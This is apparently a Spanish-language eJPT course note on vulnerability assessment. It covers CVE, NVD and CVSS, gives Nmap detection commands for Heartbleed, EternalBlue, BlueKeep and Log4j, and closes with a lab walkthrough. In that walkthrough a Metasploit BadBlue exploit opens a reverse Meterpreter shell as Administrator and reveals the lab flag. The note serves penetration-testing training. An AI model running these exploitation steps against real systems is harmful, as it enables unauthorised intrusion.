---
title: "Evaluación de Vulnerabilidades"
aliases:
  - "Vulnerability Assessment"
  - "eJPT - Evaluación de Vulnerabilidades"
course: eJPT
module: "1. Assessment Methodologies & Auditing"
type: note
tags:
  - ine/ejpt/assessment-methodologies
  - tipo/note
lang: es
---

# Evaluación de Vulnerabilidades

> **Navegación:** [Inicio](../../README.md) › [eJPT](../README.md) › [1. Metodologías de Evaluación y Auditoría](README.md)

> [!info] Prerrequisitos
> * Conceptos básicos de redes y ciberseguridad

> [!abstract] Objetivos de aprendizaje
> * Describir y reconocer vulnerabilidades, reportes de exposición y registros en bases de datos nacionales de vulnerabilidades
> * Describir la gestión de vulnerabilidades y realizar investigación técnica
> * Realizar auditorías de red

> [!example]- Laboratorios de práctica (INE / PentesterAcademy)
> `requiere suscripción`
>
> * [Windows: Easy File Sharing Server](https://attackdefense.com/challengedetails?cid=1944)

## Vulnerabilidades

🗒️ Una **vulnerabilidad** es *una debilidad en un sistema de información, en los procedimientos de seguridad del sistema, en los controles internos o en la implementación que podría ser explotada o desencadenada por una fuente de amenaza*. Al explotarse, genera un impacto negativo sobre la `confidencialidad`, `integridad` o `disponibilidad`.

* **`Capa física`** (`Physical layer`) - `Ej.` personas, controles físicos, bóvedas, cerraduras de puertas, portones, cercas, cámaras, lectores de tarjetas, etc. También pueden existir vulnerabilidades en estos elementos, explotables mediante técnicas de ingeniería social o explotación de hardware para obtener acceso físico.
* Las vulnerabilidades en un equipo provienen del sistema operativo, los sistemas y los servicios instalados, y son descubiertas por *ingenieros DevSec, investigadores de seguridad, pentesters, desarrolladores de software y usuarios*.
* [**NVD** (**N**ational **V**ulnerability **D**atabase)](https://nvd.nist.gov/general): repositorio gubernamental de Estados Unidos con datos de gestión de vulnerabilidades basados en estándares, representados mediante **SCAP** (**S**ecurity **C**ontent **A**utomation **P**rotocol) y mantenido por el [NIST](https://www.nist.gov/).
* Todas las vulnerabilidades en la NVD tienen asignado un identificador CVE.

🗒️ El programa [**`CVE`** (**C**ommon **V**ulnerabilities and **E**xposures)](https://nvd.nist.gov/general/cve-process) es un glosario público de vulnerabilidades identificadas en bases de código específicas, aplicaciones de software o bibliotecas abiertas, mantenido por la corporación MITRE. Un **CVE ID** único es asignado principalmente por MITRE o por las **CNA** (**C**VE **N**umbering **A**uthorities), lo que permite a partes interesadas, proveedores e investigadores identificar de forma común exploits y vulnerabilidades nuevas o únicas.

* [Nuevo sitio web de CVE](https://www.cve.org/)
* **`Ej.`** - Vulnerabilidades críticas de alto impacto:
  * [CVE-2014-0160 - Heartbleed](https://nvd.nist.gov/vuln/detail/CVE-2014-0160)
  * [CVE-2017-0143 - EternalBlue](https://nvd.nist.gov/vuln/detail/CVE-2017-0143)
  * [CVE-2021-44228 - Apache Log4j](https://nvd.nist.gov/vuln/detail/CVE-2021-44228)

| [Componentes de una Página CVE](https://nvd.nist.gov/vuln/vulnerability-detail-pages) |
| :-----------------------------------------------------------------------------------: |
|                                      Descripción                                      |
|                                       Severidad                                       |
|                     Referencias (Avisos, Soluciones, Herramientas)                    |
|                              Enumeración de Debilidades                               |
|                        Configuraciones de Software Afectadas                          |

🗒️ El [**`CVSS`** (**C**ommon **V**ulnerability **S**coring **S**ystem)](https://nvd.nist.gov/vuln-metrics/cvss) es el método empleado para proporcionar una medida cualitativa y numérica de la severidad, compuesto por tres grupos de métricas: Base, Temporal y Ambiental (_Environmental_).

* Los exploits [**Zero-day**](https://www.crowdstrike.com/cybersecurity-101/zero-day-exploit/) corresponden a vulnerabilidades aún no descubiertas, utilizadas ni reportadas públicamente, o descubiertas por atacantes antes de que el equipo de seguridad del proveedor tenga conocimiento de ellas. `Ej.`:
  * [CVE-2021-301165 - Kaseya VSA explotada por el ransomware REvil](https://jp.tenable.com/blog/cve-2021-30116-multiple-zero-day-vulnerabilities-in-kaseya-vsa-exploited-to-distribute-ransomware?tns_redirect=true)
  * [CVE-2020-1472 - Zerologon](https://www.tenable.com/blog/cve-2020-1472-microsoft-finalizes-patch-for-zerologon-to-enable-enforcement-mode-by-default)

El alcance, el impacto y la utilidad dependerán de las **necesidades del negocio**, junto con la **gestión de riesgos** y las recomendaciones de ciberseguridad.

La gestión de riesgos incluye la **gestión de vulnerabilidades**. Al realizar un **`VA`** (**V**ulnerability **A**ssessment o evaluación de vulnerabilidades), el pentester define, identifica, clasifica y prioriza deficiencias de seguridad en sistemas informáticos, aplicaciones e infraestructuras de red. Algunos procedimientos para descubrir vulnerabilidades son:

* Escaneo (_Scanning_)
* Identificación de activos e investigación
* Pruebas de fuzzing (_Fuzz Testing_, validación del manejo de entradas)

🗒️ [**`Nessus`**](https://www.tenable.com/products/nessus) es una herramienta de escaneo de vulnerabilidades de red. Puede alojarse de forma local y utilizarse para tareas de Vulnerability Assessment.

## Casos de Estudio

### Heartbleed

* [CVE-2014-0160 - Heartbleed](https://nvd.nist.gov/vuln/detail/CVE-2014-0160)

> *Las implementaciones de (1) TLS y (2) DTLS en OpenSSL 1.0.1 anteriores a 1.0.1g no gestionan adecuadamente los paquetes de la extensión Heartbeat, lo que permite a atacantes remotos obtener información sensible de la memoria del proceso mediante paquetes manipulados que desencadenan una lectura fuera de límites (buffer over-read), como se demostró al leer claves privadas, en relación con `d1_both.c` y `t1_lib.c`; vulnerabilidad conocida como **Heartbleed**.*

* [Explicación de la vulnerabilidad Heartbleed - por Rapid7](https://www.rapid7.com/resources/openssl-heartbleed-vulnerability-explained/)

* Muestra los conjuntos de cifrado (_ciphersuites_) y compresores aceptados con el script de Nmap [ssl-enum-ciphers](https://nmap.org/nsedoc/scripts/ssl-enum-ciphers.html):

```bash
nmap -sV --script ssl-enum-ciphers -p <SECURED_PORT> <TARGET>
```

* Detecta servidores vulnerables al fallo OpenSSL Heartbleed mediante el script de Nmap [ssl-heartbleed](https://nmap.org/nsedoc/scripts/ssl-heartbleed.html), o con el módulo de enumeración de Metasploit:

```bash
nmap -sV --script ssl-heartbleed -p 443 <TARGET>
# También se pueden usar otros puertos
```

* [exploit-db.com](https://www.exploit-db.com/) también resulta muy útil:
  * ❗ **Comprueba siempre el comportamiento del exploit antes de ejecutarlo**
  * Busca `heartbleed`

![exploit-db.com - heartbleed](assets/image-20230224182932715.png)

### EternalBlue

* [CVE-2017-0143 - EternalBlue / MS17-010](https://nvd.nist.gov/vuln/detail/CVE-2017-0143)

> *El servidor SMBv1 en Microsoft Windows Vista SP2; Windows Server 2008 SP2 y R2 SP1; Windows 7 SP1; Windows 8.1; Windows Server 2012 Gold y R2; Windows RT 8.1; Windows 10 Gold, 1511 y 1607; y Windows Server 2016 permite a atacantes remotos ejecutar código arbitrario mediante paquetes manipulados, vulnerabilidad conocida como "**Windows SMB Remote Code Execution Vulnerability**". Esta vulnerabilidad es distinta de las descritas en CVE-2017-0144, CVE-2017-0145, CVE-2017-0146 y CVE-2017-0148.*
>
> Ampliamente utilizada en el [ataque del ransomware WannaCry](https://www.mandiant.com/resources/blog/smb-exploited-wannacry-use-of-eternalblue).
>
> El exploit EternalBlue, desarrollado por la NSA, fue filtrado al público en 2017 (por el grupo de hackers Shadow Brokers).

* Script específico de Nmap [smb-vuln-ms17-010](https://nmap.org/nsedoc/scripts/smb-vuln-ms17-010.html):

```bash
nmap --script smb-vuln-ms17-010 -p 445 <TARGET>
```

![exploit-db.com - EternalBlue](assets/image-20230224192544226.png)

> [!example] Laboratorio relacionado
> 🔬 Consulta el [Lab 2 - EternalBlue aquí](../hostnetwork-penetration-testing/1-system-attack/windows-attacks/smb-psexec.md).

### BlueKeep

* [CVE-2019-0708 - BlueKeep](https://nvd.nist.gov/vuln/detail/CVE-2019-0708)

> *Existe una vulnerabilidad de ejecución remota de código (RCE) en Remote Desktop Services (anteriormente conocido como Terminal Services) cuando un atacante no autenticado se conecta al sistema objetivo mediante RDP y envía solicitudes especialmente diseñadas, conocida como **Remote Desktop Services Remote Code Execution Vulnerability**.*
>
> La vulnerabilidad fue hecha pública por Microsoft en mayo de 2019 y afectó a Windows XP, Windows Vista, Windows 7 y Windows Server 2008 y R2.
>
> Permite acceder a un bloque de memoria del kernel, posibilitando que el atacante ejecute código arbitrario de forma remota a nivel de sistema sin autenticación.

* Las **PoC** (**P**roof **o**f **C**oncept) y exploits públicos de BlueKeep pueden contener código malicioso.

![exploit-db.com - BlueKeep](assets/image-20230314212629872.png)

> [!example] Laboratorio relacionado
> 🔬 Consulta el [Lab 2 - BlueKeep aquí](../hostnetwork-penetration-testing/1-system-attack/windows-attacks/rdp.md).

### Log4J

* [CVE-2021-44228 - Apache Log4j](https://nvd.nist.gov/vuln/detail/CVE-2021-44228)

> *Las funcionalidades JNDI de Apache Log4j2 2.0-beta9 hasta 2.15.0 (excluyendo las versiones de seguridad 2.12.2, 2.12.3 y 2.3.1) utilizadas en configuración, mensajes de log y parámetros no protegen frente a endpoints LDAP y otros endpoints relacionados con JNDI controlados por el atacante. Un atacante que controle mensajes de log o sus parámetros puede ejecutar código arbitrario cargado desde servidores LDAP cuando la sustitución de búsqueda de mensajes está habilitada. A partir de log4j 2.15.0 este comportamiento se desactivó por defecto, y desde la versión 2.16.0 (junto con 2.12.2, 2.12.3 y 2.3.1) esta funcionalidad fue eliminada por completo. Esta vulnerabilidad afecta únicamente a `log4j-core` y no a `log4net`, `log4cxx` ni a otros proyectos de Apache Logging Services.*

* [**`nmap-log4shell`**](https://github.com/giterlizzi/nmap-log4shell): script NSE para detectar la vulnerabilidad RCE de Apache Log4j.

```bash
nmap --script log4shell.nse --script-args log4shell.callback-server=<CALLBACK_SERVER_IP>:1389 -p 8080 <TARGET_HOST>
```

![exploit-db.com - Log4j](assets/image-20230224193717616.png)

***

## Laboratorio Vulnerable

> [!example] Laboratorio de práctica
> 🔬 [Windows: Easy File Sharing Server](https://attackdefense.com/challengedetails?cid=1944)
>
> * IP objetivo: `10.2.28.13`
> * Realizar fingerprinting de la aplicación y explotar la vulnerabilidad encontrada

```bash
ping 10.2.28.13
nmap -sV 10.2.28.13
```

```bash
80/tcp    open  http               BadBlue httpd 2.7
135/tcp   open  msrpc              Microsoft Windows RPC
139/tcp   open  netbios-ssn        Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds       Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
3389/tcp  open  ssl/ms-wbt-server?
49152/tcp open  msrpc              Microsoft Windows RPC
49153/tcp open  msrpc              Microsoft Windows RPC
49154/tcp open  msrpc              Microsoft Windows RPC
49155/tcp open  msrpc              Microsoft Windows RPC
49165/tcp open  msrpc              Microsoft Windows RPC
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows
```

![Escaneo con nmap](assets/image-20230225105213357.png)

* Investiga la vulnerabilidad de `BadBlue httpd 2.7` utilizando diversas fuentes:
  * Búsqueda en Google
  * [NVD - CVE-2007-6377](https://nvd.nist.gov/vuln/detail/CVE-2007-6377)
  * [exploit-db.com](https://www.exploit-db.com/)
  * [cvedetails.com - CVE-2007-6377](https://www.cvedetails.com/cve/CVE-2007-6377/)

> *Un stack-based buffer overflow en la funcionalidad PassThru de `ext.dll` en BadBlue 2.72b y versiones anteriores permite a atacantes remotos ejecutar código arbitrario mediante una cadena de consulta (query string) larga.*

* Busca exploits en [exploit-db.com](https://www.exploit-db.com/exploits/16806) o utiliza una herramienta de línea de comandos como **`searchsploit`**.

![exploit-db.com - BadBlue](assets/image-20230225105014570.png)

### [searchsploit](https://www.exploit-db.com/searchsploit)

> **`searchsploit`** - *herramienta de búsqueda por línea de comandos para Exploit-DB*. Permite consultar una copia de Exploit Database sin conexión a Internet.

![searchsploit badblue 2.7](assets/image-20230225105609443.png)

* Utiliza Metasploit para explotar el objetivo con el [módulo PassThru Buffer Overflow](https://www.rapid7.com/db/modules/exploit/windows/http/badblue_passthru/):

  * *Este módulo explota un stack buffer overflow en la funcionalidad PassThru de `ext.dll` en BadBlue 2.72b y versiones anteriores.*

> [!warning] Advertencia
> **Antes de ejecutar un exploit, revisa SIEMPRE su [código fuente](https://github.com/rapid7/metasploit-framework/blob/master//modules/exploits/windows/http/badblue_passthru.rb)** para entender exactamente qué hace.

```bash
msfconsole
```

```bash
search badblue 2.7
use exploit/windows/http/badblue_passthru
set RHOSTS 10.2.28.13
exploit
```

```bash
[*] Started reverse TCP handler on 10.10.24.3:4444 
[*] Trying target BadBlue EE 2.7 Universal...
[*] Sending stage (180291 bytes) to 10.2.28.13
[*] Meterpreter session 1 opened (10.10.24.3:4444 -> 10.2.28.13:49330) at 2023-02-25 15:32:52 +0530

meterpreter > getuid
Server username: WIN-OMCNBKR66MN\Administrator
```

* Utiliza comandos de [Meterpreter](https://www.offsec.com/metasploit-unleashed/about-meterpreter/) para localizar la flag:

```bash
shell
cd /
dir
type flag.txt
```

> [!success]- Revelar Flag 🚩
> `70a569da306697d64fc6c19afea37d94`
>
> ![](assets/image-20230225111659349.png)

***
